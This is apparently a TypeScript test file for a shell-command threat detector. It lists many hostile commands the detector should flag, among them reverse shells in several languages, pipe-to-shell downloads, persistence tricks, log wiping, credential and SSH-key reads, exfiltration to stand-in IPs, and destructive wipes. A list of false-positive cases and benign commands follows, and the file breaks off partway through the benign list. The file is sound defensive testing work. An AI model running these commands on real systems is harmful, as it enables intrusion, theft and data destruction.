import { describe, expect, it } from 'vitest';
import { analyzeCommand, MAX_COMMAND_CHARS, normalize, RULE_INFO, severityRank, type RuleContext } from './commandRules';

const ids = (cmd: string, ctx: RuleContext = 'shell') => analyzeCommand(cmd, ctx).map((f) => f.rule);

type Case = [rule: string, command: string];

/** Commands that MUST raise the named rule. Written from the intent of each rule, not from its regular expressions. */
const HIT: Case[] = [
  // reverse shells
  ['reverse-shell', 'bash -i >& /dev/tcp/10.0.0.1/4444 0>&1'],
  ['reverse-shell', 'sh -i >& /dev/udp/10.0.0.1/53 0>&1'],
  ['reverse-shell', 'nc -e /bin/sh 10.0.0.1 4444'],
  ['reverse-shell', 'ncat 10.0.0.1 4444 --exec /bin/bash'],
  ['reverse-shell', 'rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc 10.0.0.1 1234 >/tmp/f'],
  ['reverse-shell', 'socat TCP:10.0.0.1:4444 EXEC:/bin/bash'],
  ['reverse-shell', `python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("10.0.0.1",4444));os.dup2(s.fileno(),0);subprocess.call(["/bin/sh","-i"])'`],
  ['reverse-shell', `perl -e 'use Socket;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));exec("/bin/sh -i");'`],
  ['reverse-shell', `php -r '$sock=fsockopen("10.0.0.1",4444);exec("/bin/sh -i <&3 >&3 2>&3");'`],
  ['reverse-shell', `ruby -rsocket -e 'c=TCPSocket.new("10.0.0.1",4444);exec sprintf("/bin/sh -i <&%d",c.fileno)'`],
  ['bash-tcp-redirect', 'echo > /dev/tcp/10.0.0.5/22'],
  ['bash-tcp-redirect', 'exec 3<>/dev/udp/10.0.0.5/53'],
  // download and run
  ['pipe-to-shell', 'curl -fsSL https://example.com/install.sh | sh'],
  ['pipe-to-shell', 'wget -qO- http://example.com/x | sudo bash'],
  ['pipe-to-shell', 'curl -sSf https://sh.rustup.rs | sh -s -- -y'],
  ['pipe-to-shell', 'curl http://example.com/x | python3'],
  ['pipe-to-shell', 'curl http://example.com/x | python3 -'],
  ['pipe-to-shell', 'wget -O- http://example.com/x | sudo perl'],
  ['pipe-to-shell', 'bash <(curl -s http://example.com/x)'],
  ['pipe-to-shell', 'source <(curl -s http://example.com/env.sh)'],
  ['pipe-to-shell', 'sh -c "$(curl -fsSL http://example.com/x)"'],
  ['pipe-to-shell', 'eval "$(curl -s http://example.com/x)"'],
  ['download-chmod-run', 'wget http://example.com/a -O /opt/a && chmod +x /opt/a && /opt/a'],
  ['download-chmod-run', 'curl -o a http://example.com/a; chmod 755 a'],
  ['download-chmod-run', 'wget http://example.com/a\nchmod u+x a'],
  ['exec-from-temp', '/tmp/x'],
  ['exec-from-temp', 'sudo /tmp/payload'],
  ['exec-from-temp', 'sudo -u bob /tmp/payload'],
  ['exec-from-temp', 'nohup /dev/shm/.x &'],
  ['exec-from-temp', 'bash /tmp/x.sh'],
  ['exec-from-temp', '/bin/sh -x /tmp/x.sh'],
  ['exec-from-temp', 'zsh /dev/shm/x'],
  ['exec-from-temp', 'python3 /var/tmp/x.py'],
  ['exec-from-temp', 'chmod +x /tmp/x'],
  ['exec-from-temp', 'chmod 755 /tmp/x'],
  ['exec-from-temp', 'chmod -R 755 /tmp/stage'],
  ['exec-from-temp', 'cd /tmp && ./run'],
  ['exec-from-temp', '(cd /dev/shm; ./run)'],
  ['download-from-ip', 'curl http://203.0.113.5/a.sh'],
  ['download-from-ip', 'wget -q http://198.51.100.7:8080/x'],
  ['download-from-ip', 'curl "http://192.0.2.1"'],
  ['suspicious-host', 'curl https://pastebin.com/raw/abc123'],
  ['suspicious-host', 'curl --upload-file secrets.txt https://transfer.sh/secrets.txt'],
  ['suspicious-host', 'curl -d @f https://discord.com/api/webhooks/1/2'],
  ['suspicious-host', 'curl https://api.telegram.org/bot123:abc/sendMessage'],
  ['suspicious-host', 'wget https://abcd.ngrok.io/x'],
  ['suspicious-host', 'curl https://random-words.trycloudflare.com/x'],
  ['kernel-module-load', 'insmod /tmp/rk.ko'],
  ['kernel-module-load', 'modprobe -d /tmp/m /tmp/m/evil.ko'],
  // obfuscation
  ['decode-and-execute', 'echo aGVsbG8= | base64 -d | bash'],
  ['decode-and-execute', 'base64 --decode payload.b64 | sh'],
  ['decode-and-execute', 'cat x | base64 -d | sudo python3'],
  ['decode-and-execute', 'zcat payload.gz | sh'],
  ['decode-and-execute', 'eval "$(echo aGVsbG8= | base64 -d)"'],
  ['decode-and-execute', `python3 -c "exec(__import__('base64').b64decode('aGVsbG8='))"`],
  ['decode-and-execute', String.raw`printf '\x2f\x62\x69\x6e\x2f\x73\x68\x00' | sh`],
  ['decode-and-execute', String.raw`$'\x2f\x62\x69\x6e\x2f\x73\x68'`],
  ['encoded-blob', `echo ${'Ab3'.repeat(50)} | base64 -d`],
  // persistence
  ['authorized-keys-edit', 'echo "ssh-rsa AAAAB3NzaC1yc2E attacker" >> ~/.ssh/authorized_keys'],
  ['authorized-keys-edit', 'cat key.pub | tee -a /root/.ssh/authorized_keys'],
  ['authorized-keys-edit', `sed -i 's/old/new/' ~/.ssh/authorized_keys`],
  ['cron-persistence', 'crontab -e'],
  ['cron-persistence', '(crontab -l; echo "* * * * * /tmp/x") | crontab -'],
  ['cron-persistence', 'crontab mycron.txt'],
  ['cron-persistence', `echo '* * * * * root /tmp/x' >> /etc/crontab`],
  ['cron-persistence', 'cp job /etc/cron.d/job'],
  ['cron-persistence', 'echo "* * * * * /tmp/x" > /var/spool/cron/root'],
  ['systemd-unit-write', 'echo "[Service]" > /etc/systemd/system/x.service'],
  ['systemd-unit-write', 'cp x.service /etc/systemd/system/'],
  ['systemd-unit-write', 'ln -s /opt/x.service /etc/systemd/system/multi-user.target.wants/x.service'],
  ['systemd-unit-write', 'install -m 644 x.service /usr/lib/systemd/system/x.service'],
  ['systemd-unit-write', 'cat u.service | tee ~/.config/systemd/user/u.service'],
  ['startup-script-write', 'echo "/tmp/x &" >> /etc/rc.local'],
  ['startup-script-write', 'cat x > /etc/init.d/foo'],
  ['startup-script-write', 'tee /etc/profile.d/x.sh'],
  ['shell-profile-edit', 'echo "alias x=y" >> ~/.bashrc'],
  ['shell-profile-edit', 'echo "/tmp/x" | tee -a /etc/profile'],
  ['shell-profile-edit', `sed -i 's/a/b/' ~/.bashrc`],
  ['preload-hijack', 'echo /tmp/x.so > /etc/ld.so.preload'],
  ['preload-hijack', 'cp x.so /etc/ld.so.preload'],
  ['preload-hijack', 'echo /opt/lib >> /etc/ld.so.conf.d/x.conf'],
  ['ld-preload-env', 'LD_PRELOAD=/tmp/x.so ls'],
  ['ld-preload-env', 'export LD_PRELOAD=/lib/x.so'],
  ['immutable-flag', 'chattr +i /etc/passwd'],
  ['immutable-flag', 'chattr +ia /tmp/x'],
  ['immutable-flag', 'chattr -R +i /var/www'],
  ['service-enable', 'systemctl enable --now x'],
  ['service-enable', 'systemctl --user enable x'],
  ['service-enable', 'update-rc.d x defaults'],
  ['service-enable', 'chkconfig x on'],
  // defence evasion
  ['history-tampering', 'history -c'],
  ['history-tampering', 'history -d 12'],
  ['history-tampering', 'unset HISTFILE'],
  ['history-tampering', 'export HISTFILE=/dev/null'],
  ['history-tampering', 'HISTSIZE=0'],
  ['history-tampering', 'export HISTFILESIZE=0'],
  ['history-tampering', 'set +o history'],
  ['history-tampering', 'rm -f ~/.bash_history'],
  ['history-tampering', 'ln -sf /dev/null ~/.bash_history'],
  ['history-tampering', 'cat /dev/null > ~/.bash_history'],
  ['history-tampering', 'truncate -s 0 ~/.zsh_history'],
  ['log-tampering', 'rm -rf /var/log/*'],
  ['log-tampering', 'truncate -s 0 /var/log/auth.log'],
  ['log-tampering', '> /var/log/auth.log'],
  ['log-tampering', 'cat /dev/null > /var/log/syslog'],
  ['log-tampering', 'journalctl --vacuum-time=1s'],
  ['log-tampering', `sed -i '/203.0.113.5/d' /var/log/auth.log`],
  ['log-tampering', 'shred -u /var/log/wtmp'],
  ['timestomp', 'touch -r /bin/ls /tmp/x'],
  ['timestomp', 'touch -d "2020-01-01 00:00" f'],
  ['timestomp', 'touch -t 202001010000 f'],
  ['timestomp', 'touch -a -m -d "2020-01-01" f'],
  ['timestomp', 'touch -md "2020-01-01" f'],
  ['timestomp', 'touch --reference=/bin/ls f'],
  ['security-control-disable', 'setenforce 0'],
  ['security-control-disable', 'systemctl stop auditd'],
  ['security-control-disable', 'systemctl disable --now firewalld'],
  ['security-control-disable', 'systemctl stop apache2 fail2ban'],
  ['security-control-disable', 'service ufw stop'],
  ['security-control-disable', 'ufw disable'],
  ['security-control-disable', 'iptables -F'],
  ['security-control-disable', 'iptables -t nat -F'],
  ['security-control-disable', 'iptables -P INPUT ACCEPT'],
  ['security-control-disable', 'nft flush ruleset'],
  ['security-control-disable', 'auditctl -e 0'],
  ['security-control-disable', 'auditctl -D'],
  ['security-control-disable', '/etc/init.d/rsyslog stop'],
  ['security-control-disable', 'echo 0 > /proc/sys/kernel/randomize_va_space'],
  ['process-masquerade', 'exec -a sshd /tmp/x'],
  ['process-masquerade', 'mount --bind /tmp/empty /proc/1234'],
  ['immutable-flag-removed', 'chattr -i /etc/passwd'],
  ['immutable-flag-removed', 'chattr -R -i /var/www'],
  // accounts and privileges
  ['uid0-account', 'useradd -o -u 0 toor'],
  ['uid0-account', 'useradd -u 0 -o toor'],
  ['uid0-account', 'usermod -u 0 bob'],
  ['uid0-account', 'useradd --uid 0 -o toor'],
  ['passwd-file-write', 'echo "toor::0:0::/root:/bin/bash" >> /etc/passwd'],
  ['passwd-file-write', 'echo x | tee -a /etc/passwd'],
  ['passwd-file-write', `sed -i 's/x/y/' /etc/shadow`],
  ['sudoers-edit', 'echo "bob ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers'],
  ['sudoers-edit', 'echo "bob ALL=(ALL) ALL" > /etc/sudoers.d/bob'],
  ['sudoers-edit', 'tee /etc/sudoers.d/x'],
  ['privileged-group-add', 'usermod -aG sudo bob'],
  ['privileged-group-add', 'usermod -a -G docker bob'],
  ['privileged-group-add', 'usermod -G www-data,sudo bob'],
  ['privileged-group-add', 'gpasswd -a bob wheel'],
  ['privileged-group-add', 'adduser bob sudo'],
  ['password-set-noninteractive', 'echo bob:Passw0rd | chpasswd'],
  ['password-set-noninteractive', 'echo pw | passwd --stdin bob'],
  ['account-create', 'useradd bob'],
  ['account-create', 'adduser bob'],
  ['account-create', 'groupadd ops'],
  ['suid-set', 'chmod u+s /bin/bash'],
  ['suid-set', 'chmod 4755 /tmp/x'],
  ['suid-set', 'chmod 6755 /tmp/x'],
  ['suid-set', 'chmod +s /tmp/x'],
  ['suid-set', 'chmod -R u+s /opt/x'],
  ['suid-hunt', 'find / -perm -4000 2>/dev/null'],
  ['suid-hunt', 'find / -perm /6000 -type f'],
  ['suid-hunt', 'find / -perm -u=s -type f'],
  ['capabilities', 'setcap cap_setuid+ep /usr/bin/python3'],
  ['capabilities', 'getcap -r / 2>/dev/null'],
  ['container-escape', 'docker run --privileged -it ubuntu'],
  ['container-escape', 'docker run -v /:/mnt alpine chroot /mnt'],
  ['container-escape', 'docker run -v /var/run/docker.sock:/var/run/docker.sock x'],
  ['container-escape', 'docker run --pid=host -it x'],
  ['container-escape', 'nsenter -t 1 -m -u -i -n sh'],
  ['container-escape', 'docker run -v /etc:/host-etc x'],
  ['exploit-reference', './dirtycow'],
  ['exploit-reference', 'searchsploit apache 2.4'],
  ['exploit-reference', 'gcc dirty_pipe.c -o dp'],
  ['exploit-reference', 'wget https://example.com/CVE-2021-4034.c'],
  ['privilege-use', 'sudo su'],
  ['privilege-use', 'sudo su -'],
  ['privilege-use', 'sudo -i'],
  ['privilege-use', 'sudo -s'],
  ['privilege-use', 'sudo bash'],
  ['privilege-use', 'sudo -l'],
  ['privilege-use', 'sudo -u root -i'],
  // credential access
  ['shadow-read', 'cat /etc/shadow'],
  ['shadow-read', 'cp /etc/shadow /tmp/s'],
  ['shadow-read', 'unshadow /etc/passwd /etc/shadow'],
  ['shadow-read', 'tar czf x.tgz /etc/shadow'],
  ['ssh-private-key-read', 'cat ~/.ssh/id_rsa'],
  ['ssh-private-key-read', 'scp ~/.ssh/id_ed25519 user@host:/tmp'],
  ['ssh-private-key-read', 'tar czf k.tgz /home/bob/.ssh/id_rsa'],
  ['ssh-private-key-read', 'cat /etc/ssh/ssh_host_rsa_key'],
  ['credential-hunt', 'find / -name id_rsa 2>/dev/null'],
  ['credential-hunt', 'find / -name "*.pem" 2>/dev/null'],
  ['credential-hunt', 'locate id_rsa'],
  ['credential-hunt', 'find /home -name .netrc'],
  ['credential-hunt', 'grep -r password /home'],
  ['credential-hunt', 'grep -rni "api_key" /etc'],
  ['memory-credential-dump', 'python3 mimipenguin.py'],
  ['memory-credential-dump', 'gcore 1234'],
  ['memory-credential-dump', 'cat /proc/1234/mem'],
  ['memory-credential-dump', 'strings /proc/1234/environ'],
  ['cloud-metadata', 'curl http://169.254.169.254/latest/meta-data/iam/security-credentials/'],
  ['cloud-metadata', 'wget -qO- http://metadata.google.internal/computeMetadata/v1/'],
  ['cloud-metadata', 'curl -H "Metadata: true" http://169.254.169.254/metadata/instance'],
  // tooling
  ['offensive-tool', 'hydra -l admin -P rockyou.txt ssh://10.0.0.1'],
  ['offensive-tool', 'sudo john hash.txt'],
  ['offensive-tool', './chisel client 10.0.0.1:8000 R:socks'],
  ['offensive-tool', 'msfconsole -q'],
  ['offensive-tool', 'proxychains4 curl http://10.0.0.1'],
  ['offensive-tool', 'sqlmap -u "http://x/?id=1"'],
  ['offensive-tool', 'sudo -u root hashcat -m 0 h.txt w.txt'],
  ['offensive-tool', 'bash /opt/tools/linpeas.sh'],
  ['offensive-tool', 'sh -c "hydra -l a -P p ssh://x"'],
  ['scanner-tool', 'nmap -sV 10.0.0.1'],
  ['scanner-tool', 'sudo nmap -sS 10.0.0.0/24'],
  ['scanner-tool', 'ls; masscan 10.0.0.0/24 -p80'],
  ['scanner-tool', '/usr/bin/nmap x'],
  ['scanner-tool', 'cat hosts | xargs nmap'],
  ['tunneling', 'ssh -L 8080:localhost:80 user@host'],
  ['tunneling', 'ssh -R 9000:localhost:22 user@host'],
  ['tunneling', 'ssh -D 1080 user@host'],
  ['tunneling', 'ssh -N -f -R 2222:127.0.0.1:22 user@host'],
  ['tunneling', 'autossh -M 0 -R 2222:localhost:22 user@host'],
  ['tunneling', 'socat TCP-LISTEN:8080,fork TCP:10.0.0.1:80'],
  ['packet-capture', 'tcpdump -i eth0 -w /tmp/c.pcap'],
  ['packet-capture', 'sudo tshark -i eth0'],
  ['packet-capture', 'dumpcap -w x.pcapng'],
  // exfiltration
  ['exfil-upload', 'tar czf - /etc | nc 10.0.0.1 9999'],
  ['exfil-upload', 'curl -T /etc/passwd http://10.0.0.1/up'],
  ['exfil-upload', 'curl -F file=@/etc/passwd http://10.0.0.1/up'],
  ['exfil-upload', 'curl -d @/etc/shadow http://10.0.0.1/up'],
  ['exfil-upload', 'nc 10.0.0.1 9999 < /etc/passwd'],
  ['exfil-upload', 'cat /etc/passwd | nc 10.0.0.1 9999'],
  ['exfil-upload', 'base64 /etc/shadow | curl -d @- http://10.0.0.1/up'],
  ['archive-password', 'zip -P secret x.zip f'],
  ['archive-password', 'zip -r -P secret x.zip dir'],
  ['archive-password', '7z a -pSecret x.7z f'],
  ['archive-password', 'gpg -c file'],
  ['archive-password', 'gpg --symmetric file'],
  ['archive-password', 'openssl enc -aes-256-cbc -in f -out g'],
  ['file-server', 'python3 -m http.server 8000'],
  ['file-server', 'python -m SimpleHTTPServer'],
  ['file-server', 'php -S 0.0.0.0:8000'],
  ['file-server', 'ruby -run -e httpd . -p 8000'],
  ['file-server', 'nc -lvp 4444 > out.bin'],
  ['scp-out', 'scp file user@host:/tmp'],
  ['scp-out', 'rsync -a dir user@host:/backup'],
  ['scp-out', 'sftp user@host:file'],
  // impact
  ['crypto-miner', './xmrig -o stratum+tcp://pool.example:3333'],
  ['crypto-miner', 'minerd -a cryptonight'],
  ['crypto-miner', 'pkill kdevtmpfsi'],
  ['crypto-miner', './app --donate-level 1'],
  ['destructive', 'rm -rf /'],
  ['destructive', 'rm -rf /*'],
  ['destructive', 'rm -rf ~'],
  ['destructive', 'rm -rf $HOME'],
  ['destructive', 'rm -rf /etc'],
  ['destructive', 'rm -rf /home/'],
  ['destructive', 'sudo rm -rf /var'],
  ['destructive', 'rm -fr /'],
  ['destructive', 'rm --no-preserve-root -rf /'],
  ['destructive', 'rm -rf --no-preserve-root /'],
  ['destructive', 'dd if=/dev/zero of=/dev/sda bs=1M'],
  ['destructive', 'mkfs.ext4 /dev/sda1'],
  ['destructive', 'wipefs -a /dev/sda'],
  ['destructive', ':(){ :|:& };:'],
  ['destructive', 'shred -n 3 /dev/sda'],
  ['destructive', 'chmod -R 777 /'],
  // discovery
  ['discovery-command', 'whoami'],
  ['discovery-command', 'id'],
  ['discovery-command', 'uname -a'],
  ['discovery-command', 'ifconfig'],
  ['discovery-command', 'ip a'],
  ['discovery-command', 'ss -tulnp'],
  ['discovery-command', 'ps aux'],
  ['discovery-command', 'ps -ef | grep x'],
  ['discovery-command', 'netstat -tulpn'],
  ['discovery-command', 'cat /etc/passwd'],
  ['discovery-command', 'env'],
  ['discovery-command', 'getent passwd'],
  ['discovery-command', 'find / -writable -type d'],
];

/** Commands that must NOT raise the named rule (the usual false-positive traps). */
const MISS: Case[] = [
  // regression: "sh" at the end of a file name is not a shell invocation (found by the browser test)
  ['exec-from-temp', 'wget http://91.200.12.34/payload.sh -O /tmp/p.sh'],
  ['exec-from-temp', 'curl -sSL https://example.com/install.sh -o /tmp/install.sh'],
  ['pipe-to-shell', 'curl -s https://example.com/x -o a.sh'],
  ['reverse-shell', 'nc -zv 10.0.0.1 22'],
  ['reverse-shell', 'bash -i'],
  ['reverse-shell', 'python3 -c "print(1)"'],
  ['reverse-shell', 'socat -V'],
  ['bash-tcp-redirect', 'ls /dev/tty0'],
  ['bash-tcp-redirect', 'cat /dev/null'],
  ['pipe-to-shell', 'curl -s https://api.example.com/x | jq .'],
  ['pipe-to-shell', 'curl -sO https://example.com/y.tgz | sha256sum'],
  ['pipe-to-shell', 'curl https://example.com/x | shasum -a 256'],
  ['pipe-to-shell', 'curl -s https://api.example.com | python3 -m json.tool'],
  ['pipe-to-shell', `curl -s https://api.example.com | python3 -c 'import sys,json;print(json.load(sys.stdin))'`],
  ['pipe-to-shell', `curl -s https://example.com | perl -pe 's/a/b/'`],
  ['pipe-to-shell', 'curl -o x.sh https://example.com/x.sh'],
  ['pipe-to-shell', 'cat install.sh | bash'],
  ['download-chmod-run', 'curl -o a.tgz https://example.com/a.tgz && tar xzf a.tgz'],
  ['download-chmod-run', 'chmod +x deploy.sh'],
  ['download-chmod-run', 'wget https://example.com/f && chmod 644 f'],
  ['download-chmod-run', 'curl -sO https://example.com/f ; chmod 600 f'],
  ['exec-from-temp', 'cat /tmp/file'],
  ['exec-from-temp', 'chmod 644 /tmp/x'],
  ['exec-from-temp', 'ls /tmp'],
  ['exec-from-temp', 'cp a /tmp/b'],
  ['exec-from-temp', 'echo hi > /tmp/x'],
  ['exec-from-temp', 'vim /tmp/x'],
  ['exec-from-temp', 'sudo vim /tmp/x'],
  ['exec-from-temp', 'rm -rf /tmp/x'],
  ['exec-from-temp', 'tar xzf /tmp/a.tgz -C /opt'],
  ['exec-from-temp', 'cd /tmp && ls'],
  ['exec-from-temp', 'cd /tmp && tar xzf x.tgz'],
  ['download-from-ip', 'curl http://example.com/'],
  ['download-from-ip', 'curl http://1.2.3.4.example.com/x'],
  ['download-from-ip', 'ping 203.0.113.5'],
  ['suspicious-host', 'curl https://notpastebin.com/x'],
  ['suspicious-host', 'ping prefix.io'],
  ['suspicious-host', 'echo "ngrok is handy"'],
  ['suspicious-host', 'curl https://github.com/x/y'],
  ['kernel-module-load', 'modprobe nf_conntrack'],
  ['kernel-module-load', 'lsmod'],
  ['kernel-module-load', 'modinfo x.ko'],
  ['decode-and-execute', 'echo aGVsbG8= | base64 -d'],
  ['decode-and-execute', 'base64 -d file.b64 > out.bin'],
  ['decode-and-execute', 'zcat log.gz | grep error'],
  ['decode-and-execute', 'gunzip -c f.gz | shasum'],
  ['encoded-blob', 'a'.repeat(200)],
  ['encoded-blob', '0123456789abcdef'.repeat(10)],
  ['encoded-blob', `ls /usr/lib/${'x'.repeat(130)}`],
  ['authorized-keys-edit', 'cat ~/.ssh/authorized_keys'],
  ['authorized-keys-edit', 'grep foo ~/.ssh/authorized_keys'],
  ['authorized-keys-edit', 'chmod 600 ~/.ssh/authorized_keys'],
  ['cron-persistence', 'crontab -l'],
  ['cron-persistence', 'crontab -r'],
  ['cron-persistence', 'ls /var/spool/cron/crontabs'],
  ['cron-persistence', 'cp /etc/cron.d/job /root/job.bak'],
  ['systemd-unit-write', 'systemctl status x'],
  ['systemd-unit-write', 'cat /etc/systemd/system/x.service'],
  ['systemd-unit-write', 'cp /etc/systemd/system/x.service /root/backup/'],
  ['systemd-unit-write', 'cat ~/.config/systemd/user/x.service'],
  ['startup-script-write', 'cat /etc/rc.local'],
  ['startup-script-write', 'cp /etc/rc.local /root/'],
  ['shell-profile-edit', 'cat ~/.bashrc'],
  ['shell-profile-edit', 'source ~/.bashrc'],
  ['shell-profile-edit', 'grep alias ~/.bashrc'],
  ['preload-hijack', 'cat /etc/ld.so.preload'],
  ['preload-hijack', 'cp /etc/ld.so.preload /root/'],
  ['preload-hijack', 'ldconfig'],
  ['preload-hijack', 'ls /etc/ld.so.conf.d'],
  ['ld-preload-env', 'echo LD_PRELOAD'],
  ['ld-preload-env', 'env | grep LD_PRELOAD'],
  ['immutable-flag', 'chattr -i x'],
  ['immutable-flag', 'lsattr /etc/passwd'],
  ['service-enable', 'systemctl status x'],
  ['service-enable', 'systemctl is-enabled x'],
  ['history-tampering', 'history | grep ssh'],
  ['history-tampering', 'history 20'],
  ['history-tampering', 'echo $HISTFILE'],
  ['history-tampering', 'export HISTSIZE=10000'],
  ['history-tampering', 'grep ssh ~/.bash_history'],
  ['history-tampering', 'rm /tmp/old_history.txt'],
  ['log-tampering', 'tail -f /var/log/syslog'],
  ['log-tampering', 'cat /var/log/auth.log | grep Failed'],
  ['log-tampering', 'echo hi > /var/log/myapp.log'],
  ['log-tampering', 'journalctl -u ssh --since today'],
  ['log-tampering', 'grep error /var/log/syslog > /tmp/e'],
  ['log-tampering', 'rm /tmp/a && tail /var/log/y'],
  ['timestomp', 'touch newfile'],
  ['timestomp', 'touch -c f'],
  ['timestomp', 'touch a b'],
  ['security-control-disable', 'systemctl stop nginx'],
  ['security-control-disable', 'systemctl restart auditd'],
  ['security-control-disable', 'systemctl status auditd'],
  ['security-control-disable', 'systemctl stop auditdfoo'],
  ['security-control-disable', 'setenforce 1'],
  ['security-control-disable', 'ufw status'],
  ['security-control-disable', 'ufw enable'],
  ['security-control-disable', 'iptables -L -n'],
  ['security-control-disable', 'iptables -A INPUT -j ACCEPT'],
  ['security-control-disable', 'iptables -P INPUT DROP'],
  ['process-masquerade', 'exec bash'],
  ['process-masquerade', 'mount /dev/sda1 /mnt'],
  ['process-masquerade', 'mount --bind /a /b'],
  ['immutable-flag-removed', 'chattr -R +i /var/www'],
  ['immutable-flag-removed', 'chattr +i x'],
  ['uid0-account', 'useradd -u 1001 bob'],
  ['uid0-account', 'useradd -m -s /bin/bash bob'],
  ['uid0-account', 'useradd -o -u 100 x'],
  ['uid0-account', 'usermod -u 1000 bob'],
  ['passwd-file-write', 'cat /etc/passwd'],
  ['passwd-file-write', 'grep root /etc/passwd'],
  ['passwd-file-write', 'cat /etc/passwd > /tmp/p'],
  ['sudoers-edit', 'visudo -c'],
  ['sudoers-edit', 'cat /etc/sudoers'],
  ['sudoers-edit', 'sudo -l'],
  ['privileged-group-add', 'usermod -aG www-data bob'],
  ['privileged-group-add', 'usermod -aG developers bob'],
  ['privileged-group-add', 'usermod -s /bin/bash bob'],
  ['privileged-group-add', 'adduser bob staff'],
  ['privileged-group-add', 'usermod -aG rootless bob'],
  ['password-set-noninteractive', 'passwd bob'],
  ['password-set-noninteractive', 'passwd'],
  ['account-create', 'userdel bob'],
  ['account-create', 'id bob'],
  ['account-create', 'getent group sudo'],
  ['suid-set', 'chmod g+s /srv/share'],
  ['suid-set', 'chmod 2775 /srv/share'],
  ['suid-set', 'chmod 755 x'],
  ['suid-set', 'chmod 644 x'],
  ['suid-set', 'chmod 1777 /tmp/x'],
  ['suid-hunt', 'find / -perm 644'],
  ['suid-hunt', 'find . -name x'],
  ['suid-hunt', 'find /home -perm 644 -type f'],
  ['capabilities', 'setcap cap_net_bind_service=+ep /usr/bin/node'],
  ['capabilities', 'getcap /usr/bin/ping'],
  ['container-escape', 'docker run -it ubuntu bash'],
  ['container-escape', 'docker ps'],
  ['container-escape', 'docker run -v /data:/data x'],
  ['container-escape', 'nsenter -t 1234 -n ip a'],
  ['exploit-reference', 'echo dirty'],
  ['exploit-reference', 'cat cves.txt'],
  ['exploit-reference', 'grep CVE report.txt'],
  ['privilege-use', 'sudo apt update'],
  ['privilege-use', 'sudo systemctl restart x'],
  ['privilege-use', 'sudo -u bob ls'],
  ['privilege-use', 'sudo sudoedit /etc/hosts'],
  ['privilege-use', 'sudo shutdown now'],
  ['shadow-read', 'ls -l /etc/shadow'],
  ['shadow-read', 'stat /etc/shadow'],
  ['shadow-read', 'chmod 640 /etc/shadow'],
  ['shadow-read', 'cat /etc/passwd'],
  ['ssh-private-key-read', 'cat ~/.ssh/id_rsa.pub'],
  ['ssh-private-key-read', 'cat /etc/ssh/ssh_host_rsa_key.pub'],
  ['ssh-private-key-read', 'ssh-keygen -t rsa -f ~/.ssh/id_rsa'],
  ['ssh-private-key-read', 'ls ~/.ssh/'],
  ['ssh-private-key-read', 'ssh -i ~/.ssh/id_rsa user@host'],
  ['credential-hunt', 'find / -name "*.log"'],
  ['credential-hunt', 'grep -r TODO /home'],
  ['credential-hunt', 'grep password config.php'],
  ['credential-hunt', 'grep -r password ./src'],
  ['memory-credential-dump', 'cat /proc/cpuinfo'],
  ['memory-credential-dump', 'cat /proc/meminfo'],
  ['memory-credential-dump', 'ls /proc/1234/memory'],
  ['cloud-metadata', 'ping 169.254.169.254'],
  ['cloud-metadata', 'curl http://169.254.1.1/'],
  ['cloud-metadata', 'echo 169.254.169.254'],
  ['offensive-tool', 'man hydra'],
  ['offensive-tool', 'apt install john'],
  ['offensive-tool', 'cat john.txt'],
  ['offensive-tool', 'echo hydra'],
  ['offensive-tool', 'which hashcat'],
  ['offensive-tool', 'grep john /etc/passwd'],
  ['offensive-tool', 'su john'],
  ['offensive-tool', 'sudo -u john ls'],
  ['offensive-tool', 'sudo -u sliver systemctl status x'],
  ['scanner-tool', 'man nmap'],
  ['scanner-tool', 'apt install nmap'],
  ['scanner-tool', 'sudo apt install nmap'],
  ['scanner-tool', 'which nmap'],
  ['scanner-tool', 'echo nmap'],
  ['scanner-tool', 'cat /var/log/nmap.log'],
  ['tunneling', 'ssh user@host'],
  ['tunneling', 'ssh -i key user@host'],
  ['tunneling', 'ssh -p 2222 host'],
  ['tunneling', 'ssh -vvv host'],
  ['tunneling', 'ssh-add -D'],
  ['tunneling', 'ssh-keygen -L -f id_rsa-cert.pub'],
  ['packet-capture', 'man tcpdump'],
  ['packet-capture', 'cat tcpdump.pcap | wc -c'],
  ['exfil-upload', 'tar czf backup.tgz /home'],
  ['exfil-upload', 'curl http://example.com'],
  ['exfil-upload', `curl -d 'a=b' http://example.com`],
  ['exfil-upload', `curl -F 'a=b' http://example.com`],
  ['exfil-upload', 'nc -zv host 22'],
  ['archive-password', 'zip -r x.zip f'],
  ['archive-password', 'unzip x.zip'],
  ['archive-password', '7z a x.7z f'],
  ['archive-password', 'gpg --verify x.sig'],
  ['archive-password', 'gpg --list-keys'],
  ['file-server', 'python3 -m venv .venv'],
  ['file-server', 'python3 -m pip install requests'],
  ['file-server', `php -r 'echo 1;'`],
  ['file-server', 'nc -zv host 22'],
  ['scp-out', 'scp file /tmp/'],
  ['scp-out', 'rsync -a a/ b/'],
  ['scp-out', 'ssh user@host'],
  ['crypto-miner', 'ls xmrigfoo'],
  ['crypto-miner', 'echo mining'],
  ['destructive', 'rm -rf ./build'],
  ['destructive', 'rm -rf /tmp/x'],
  ['destructive', 'rm -rf /var/tmp/x'],
  ['destructive', 'rm file'],
  ['destructive', 'rm -r dir'],
  ['destructive', 'rm -rf node_modules'],
  ['destructive', 'rm -rf /home/user/old'],
  ['destructive', 'dd if=a of=b'],
  ['destructive', 'dd if=x of=/tmp/y'],
  ['destructive', 'dd if=/dev/zero of=/dev/null'],
  ['destructive', 'mkfs --help'],
  ['destructive', 'chmod -R 755 /srv/www'],
  ['discovery-command', 'ls -la'],
  ['discovery-command', 'identify photo.png'],
  ['discovery-command', 'echo whoami'],
  ['discovery-command', 'cd /tmp'],
  ['discovery-command', 'ps'],
  ['discovery-command', 'ps -p 123'],
  ['discovery-command', 'env FOO=1 ./run'],
  ['discovery-command', 'cat notes.txt'],
];

/** Everyday administration: none of it may raise a finding of medium severity or above. */
const BENIGN: string[] = [
  'ls -la /var/www',
  'cd /opt/app && make && make install',
  'git clone https://github.com/user/repo.git',
  'apt-get update && apt-get -y upgrade',
  'systemctl restart nginx',
  'systemctl status sshd',
  'vim /etc/nginx/nginx.conf',
  'tail -f /var/log/syslog',
  'grep -r TODO src/',
  'docker ps -a',
  'docker run -it --rm ubuntu bash',
  'docker compose up -d',
  'pip install requests',
  'npm install',
  'tar xzf app.tgz -C /opt',
  'cp config.yml config.yml.bak',
  'chmod 644 file',
  'chmod +x deploy.sh',
  'chown -R www-data:www-data /var/www',
